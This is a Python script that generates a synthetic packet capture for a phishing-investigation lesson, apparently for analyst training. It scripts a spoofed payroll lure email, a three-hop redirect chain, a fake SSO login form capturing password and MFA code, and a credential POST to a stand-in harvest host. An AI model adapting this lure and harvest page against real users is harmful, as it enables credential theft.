#!/usr/bin/env python3
"""Generate 100% synthetic RFC 1918 / RFC 5737 PCAP for Lesson 17:
Investigating Malicious Email Delivery & Phishing Redirect Chains in PCAPs.
"""
import os
import time
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lesson17_phishing_chain.pcap")

# MAC addresses (synthetic lab)
MAC_VICTIM   = "02:ec:ac:70:01:05"
MAC_GW       = "02:ec:ac:70:00:01"
MAC_MAIL     = "02:ec:ac:70:00:25"
MAC_DNS      = "02:ec:ac:70:00:10"
MAC_INTRANET = "02:ec:ac:70:00:40"
MAC_DOCS     = "02:ec:ac:70:00:42"
MAC_PORTAL   = "02:ec:ac:70:00:50"

IP_VICTIM    = "192.168.70.105"
IP_DNS       = "192.168.70.10"
IP_MAIL      = "192.168.70.25"
IP_INTRANET  = "192.168.70.40"
IP_DOCS      = "192.168.70.42"
IP_PORTAL    = "192.168.70.50"

IP_PHISH_MX  = "198.51.100.44"
IP_HOP1      = "203.0.113.21"
IP_HOP2      = "203.0.113.32"
IP_HARVEST   = "203.0.113.77"

BASE_TIME = 1766222040.0  # 2025-12-20 09:14:00 UTC (deterministic epoch)
pkts = []

def add_pkt(p, t_off):
    p.time = BASE_TIME + t_off
    pkts.append(p)

def add_dns(qname, answer_ip, txid, sport, t_off):
    q = (Ether(src=MAC_VICTIM, dst=MAC_DNS)
         / IP(src=IP_VICTIM, dst=IP_DNS)
         / UDP(sport=sport, dport=53)
         / DNS(id=txid, rd=1, qd=DNSQR(qname=qname, qtype="A")))
    add_pkt(q, t_off)
    r = (Ether(src=MAC_DNS, dst=MAC_VICTIM)
         / IP(src=IP_DNS, dst=IP_VICTIM)
         / UDP(sport=53, dport=sport)
         / DNS(id=txid, qr=1, aa=0, rd=1, ra=1,
               qd=DNSQR(qname=qname, qtype="A"),
               an=DNSRR(rrname=qname, type="A", ttl=300, rdata=answer_ip)))
    add_pkt(r, t_off + 0.018)

def add_tcp_session(c_mac, s_mac, c_ip, s_ip, sport, dport, exchanges, t_start, c_isn=100000, s_isn=500000):
    """exchanges: list of (direction, payload_bytes, dt_after_prev) where direction is 'C' or 'S'."""
    t = t_start
    c_seq = c_isn
    s_seq = s_isn

    # 3-way handshake
    add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="S", seq=c_seq), t)
    c_seq += 1
    t += 0.012
    add_pkt(Ether(src=s_mac, dst=c_mac)/IP(src=s_ip, dst=c_ip)/TCP(sport=dport, dport=sport, flags="SA", seq=s_seq, ack=c_seq), t)
    s_seq += 1
    t += 0.008
    add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), t)

    for direction, data, dt in exchanges:
        t += dt
        if direction == "C":
            add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="PA", seq=c_seq, ack=s_seq)/Raw(load=data), t)
            c_seq += len(data)
            t += 0.006
            add_pkt(Ether(src=s_mac, dst=c_mac)/IP(src=s_ip, dst=c_ip)/TCP(sport=dport, dport=sport, flags="A", seq=s_seq, ack=c_seq), t)
        else:
            add_pkt(Ether(src=s_mac, dst=c_mac)/IP(src=s_ip, dst=c_ip)/TCP(sport=dport, dport=sport, flags="PA", seq=s_seq, ack=c_seq)/Raw(load=data), t)
            s_seq += len(data)
            t += 0.006
            add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), t)

    # FIN teardown
    t += 0.015
    add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="FA", seq=c_seq, ack=s_seq), t)
    c_seq += 1
    t += 0.010
    add_pkt(Ether(src=s_mac, dst=c_mac)/IP(src=s_ip, dst=c_ip)/TCP(sport=dport, dport=sport, flags="FA", seq=s_seq, ack=c_seq), t)
    s_seq += 1
    t += 0.008
    add_pkt(Ether(src=c_mac, dst=s_mac)/IP(src=c_ip, dst=s_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), t)

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"

# --- Benign Baseline 1: intranet.ecacademy-lab.local ---
add_dns("intranet.ecacademy-lab.local", IP_INTRANET, 0x1001, 54101, 0.50)
req_b1 = (
    "GET /dashboard HTTP/1.1\r\n"
    "Host: intranet.ecacademy-lab.local\r\n"
    f"User-Agent: {UA}\r\n"
    "Accept: text/html\r\n"
    "Connection: close\r\n\r\n"
).encode()
body_b1 = b"<html><body><h1>EC Academy Intranet Dashboard</h1></body></html>"
resp_b1 = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.24.0\r\n"
    "Content-Type: text/html; charset=utf-8\r\n"
    f"Content-Length: {len(body_b1)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + body_b1
add_tcp_session(MAC_VICTIM, MAC_INTRANET, IP_VICTIM, IP_INTRANET, 51101, 80, [
    ("C", req_b1, 0.02),
    ("S", resp_b1, 0.04),
], 0.60, 110000, 510000)

# --- Benign Baseline 2: docs.ecacademy-lab.local ---
add_dns("docs.ecacademy-lab.local", IP_DOCS, 0x1002, 54102, 4.20)
req_b2 = (
    "GET /hr/policies HTTP/1.1\r\n"
    "Host: docs.ecacademy-lab.local\r\n"
    f"User-Agent: {UA}\r\n"
    "Accept: text/html\r\n"
    "Connection: close\r\n\r\n"
).encode()
body_b2 = b"<html><body><h1>HR Policies Handbook</h1></body></html>"
resp_b2 = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.24.0\r\n"
    "Content-Type: text/html; charset=utf-8\r\n"
    f"Content-Length: {len(body_b2)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + body_b2
add_tcp_session(MAC_VICTIM, MAC_DOCS, IP_VICTIM, IP_DOCS, 51102, 80, [
    ("C", req_b2, 0.02),
    ("S", resp_b2, 0.03),
], 4.30, 120000, 520000)

# --- PHASE 1: Spoofed SMTP Phishing Email Delivery (198.51.100.44 -> 192.168.70.25:25) ---
eml_data = (
    'From: "Payroll Support" <payroll@ecacademy-lab.local>\r\n'
    'To: "Sarah Chen" <sarah.chen@ecacademy-lab.local>\r\n'
    'Reply-To: <collect@drop-box-mail.test>\r\n'
    'Subject: Urgent: Q4 Direct Deposit Verification Required\r\n'
    'Date: Sun, 20 Dec 2026 09:14:12 +0000\r\n'
    'Message-ID: <88421.kp@invoice-verify-mail.test>\r\n'
    'X-Mailer: KingPhisher/1.15\r\n'
    'MIME-Version: 1.0\r\n'
    'Content-Type: text/plain; charset="utf-8"\r\n'
    '\r\n'
    'Hello Sarah,\r\n'
    '\r\n'
    'Your Q4 direct deposit routing record requires immediate re-verification\r\n'
    'before payroll closes today at 17:00. Please confirm your account here:\r\n'
    '\r\n'
    'http://click-track.promo-relay.test/r?id=88421&u=schen\r\n'
    '\r\n'
    'Regards,\r\n'
    'Payroll Support Team\r\n'
    '.\r\n'
).encode()

smtp_exchanges = [
    ("S", b"220 mail.ecacademy-lab.local ESMTP Postfix\r\n", 0.03),
    ("C", b"EHLO mail.invoice-verify-mail.test\r\n", 0.08),
    ("S", b"250-mail.ecacademy-lab.local\r\n250-PIPELINING\r\n250 SIZE 10240000\r\n", 0.04),
    ("C", b"MAIL FROM:<billing@invoice-verify-mail.test>\r\n", 0.07),
    ("S", b"250 2.1.0 Ok\r\n", 0.03),
    ("C", b"RCPT TO:<sarah.chen@ecacademy-lab.local>\r\n", 0.06),
    ("S", b"250 2.1.5 Ok\r\n", 0.03),
    ("C", b"DATA\r\n", 0.06),
    ("S", b"354 End data with <CR><LF>.<CR><LF>\r\n", 0.03),
    ("C", eml_data, 0.12),
    ("S", b"250 2.0.0 Ok: queued as 9A4C72F104\r\n", 0.06),
    ("C", b"QUIT\r\n", 0.05),
    ("S", b"221 2.0.0 Bye\r\n", 0.03),
]
add_tcp_session(MAC_GW, MAC_MAIL, IP_PHISH_MX, IP_MAIL, 49152, 25, smtp_exchanges, 12.00, 200000, 600000)

# --- PHASE 2: Victim Clicks Link -> DNS + 3-Hop HTTP 302 Redirect Chain ---
# Hop 1: click-track.promo-relay.test -> 203.0.113.21 (302 Found)
add_dns("click-track.promo-relay.test", IP_HOP1, 0x2001, 54201, 42.00)
req_h1 = (
    "GET /r?id=88421&u=schen HTTP/1.1\r\n"
    "Host: click-track.promo-relay.test\r\n"
    f"User-Agent: {UA}\r\n"
    "Accept: text/html,application/xhtml+xml\r\n"
    "Connection: close\r\n\r\n"
).encode()
resp_h1 = (
    "HTTP/1.1 302 Found\r\n"
    "Server: openresty/1.21.4\r\n"
    "Location: http://cdn-edge-redirect.test/verify/step2?t=9f2a\r\n"
    "Content-Length: 0\r\n"
    "Connection: close\r\n\r\n"
).encode()
add_tcp_session(MAC_VICTIM, MAC_GW, IP_VICTIM, IP_HOP1, 51201, 80, [
    ("C", req_h1, 0.02),
    ("S", resp_h1, 0.05),
], 42.10, 310000, 710000)

# Hop 2: cdn-edge-redirect.test -> 203.0.113.32 (302 Found)
add_dns("cdn-edge-redirect.test", IP_HOP2, 0x2002, 54202, 42.55)
req_h2 = (
    "GET /verify/step2?t=9f2a HTTP/1.1\r\n"
    "Host: cdn-edge-redirect.test\r\n"
    f"User-Agent: {UA}\r\n"
    "Referer: http://click-track.promo-relay.test/r?id=88421&u=schen\r\n"
    "Accept: text/html,application/xhtml+xml\r\n"
    "Connection: close\r\n\r\n"
).encode()
resp_h2 = (
    "HTTP/1.1 302 Found\r\n"
    "Server: Apache/2.4.57\r\n"
    "Location: http://sso-ecacademy-login.test/auth/signin?email=sarah.chen%40ecacademy-lab.local\r\n"
    "Content-Length: 0\r\n"
    "Connection: close\r\n\r\n"
).encode()
add_tcp_session(MAC_VICTIM, MAC_GW, IP_VICTIM, IP_HOP2, 51202, 80, [
    ("C", req_h2, 0.02),
    ("S", resp_h2, 0.06),
], 42.65, 320000, 720000)

# Hop 3: sso-ecacademy-login.test -> 203.0.113.77 (200 OK spoofed SSO login page)
add_dns("sso-ecacademy-login.test", IP_HARVEST, 0x2003, 54203, 43.10)
req_h3 = (
    "GET /auth/signin?email=sarah.chen%40ecacademy-lab.local HTTP/1.1\r\n"
    "Host: sso-ecacademy-login.test\r\n"
    f"User-Agent: {UA}\r\n"
    "Referer: http://cdn-edge-redirect.test/verify/step2?t=9f2a\r\n"
    "Accept: text/html,application/xhtml+xml\r\n"
    "Connection: close\r\n\r\n"
).encode()
body_h3 = (
    b'<!DOCTYPE html><html><head><title>EC Academy SSO Sign In</title></head>'
    b'<body><h2>Payroll Single Sign-On Verification</h2>'
    b'<form method="POST" action="/auth/capture">'
    b'<input name="email" value="sarah.chen@ecacademy-lab.local">'
    b'<input name="pass" type="password">'
    b'<input name="mfa_code" type="text">'
    b'<button type="submit">Verify Deposit</button></form></body></html>'
)
resp_h3 = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.22.1\r\n"
    "Content-Type: text/html; charset=utf-8\r\n"
    f"Content-Length: {len(body_h3)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + body_h3
add_tcp_session(MAC_VICTIM, MAC_GW, IP_VICTIM, IP_HARVEST, 51203, 80, [
    ("C", req_h3, 0.02),
    ("S", resp_h3, 0.06),
], 43.20, 330000, 730000)

# --- PHASE 3: Credential Harvest POST + Final Decoy Redirect ---
post_body = b"email=sarah.chen%40ecacademy-lab.local&pass=AutumnPayroll2026%21&mfa_code=492817"
req_post = (
    "POST /auth/capture HTTP/1.1\r\n"
    "Host: sso-ecacademy-login.test\r\n"
    f"User-Agent: {UA}\r\n"
    "Referer: http://sso-ecacademy-login.test/auth/signin?email=sarah.chen%40ecacademy-lab.local\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(post_body)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + post_body
resp_post = (
    "HTTP/1.1 302 Found\r\n"
    "Server: nginx/1.22.1\r\n"
    "Location: http://portal.ecacademy-lab.local/home\r\n"
    "Content-Length: 0\r\n"
    "Connection: close\r\n\r\n"
).encode()
add_tcp_session(MAC_VICTIM, MAC_GW, IP_VICTIM, IP_HARVEST, 51204, 80, [
    ("C", req_post, 0.02),
    ("S", resp_post, 0.05),
], 68.00, 340000, 740000)

# Final decoy landing on real corporate portal
add_dns("portal.ecacademy-lab.local", IP_PORTAL, 0x2004, 54204, 68.40)
req_decoy = (
    "GET /home HTTP/1.1\r\n"
    "Host: portal.ecacademy-lab.local\r\n"
    f"User-Agent: {UA}\r\n"
    "Referer: http://sso-ecacademy-login.test/auth/signin?email=sarah.chen%40ecacademy-lab.local\r\n"
    "Accept: text/html\r\n"
    "Connection: close\r\n\r\n"
).encode()
body_decoy = b"<html><body><h1>EC Academy Employee Portal - Home</h1></body></html>"
resp_decoy = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.24.0\r\n"
    "Content-Type: text/html; charset=utf-8\r\n"
    f"Content-Length: {len(body_decoy)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + body_decoy
add_tcp_session(MAC_VICTIM, MAC_PORTAL, IP_VICTIM, IP_PORTAL, 51205, 80, [
    ("C", req_decoy, 0.02),
    ("S", resp_decoy, 0.03),
], 68.50, 350000, 750000)

# --- Benign Baseline 3 (closing normal traffic) ---
req_b3 = (
    "GET /news HTTP/1.1\r\n"
    "Host: intranet.ecacademy-lab.local\r\n"
    f"User-Agent: {UA}\r\n"
    "Accept: text/html\r\n"
    "Connection: close\r\n\r\n"
).encode()
body_b3 = b"<html><body><h1>Company News</h1></body></html>"
resp_b3 = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.24.0\r\n"
    "Content-Type: text/html; charset=utf-8\r\n"
    f"Content-Length: {len(body_b3)}\r\n"
    "Connection: close\r\n\r\n"
).encode() + body_b3
add_tcp_session(MAC_VICTIM, MAC_INTRANET, IP_VICTIM, IP_INTRANET, 51206, 80, [
    ("C", req_b3, 0.02),
    ("S", resp_b3, 0.03),
], 76.00, 360000, 760000)

pkts.sort(key=lambda p: p.time)
wrpcap(OUT, pkts)
print(f"WROTE {OUT} ({len(pkts)} packets)")
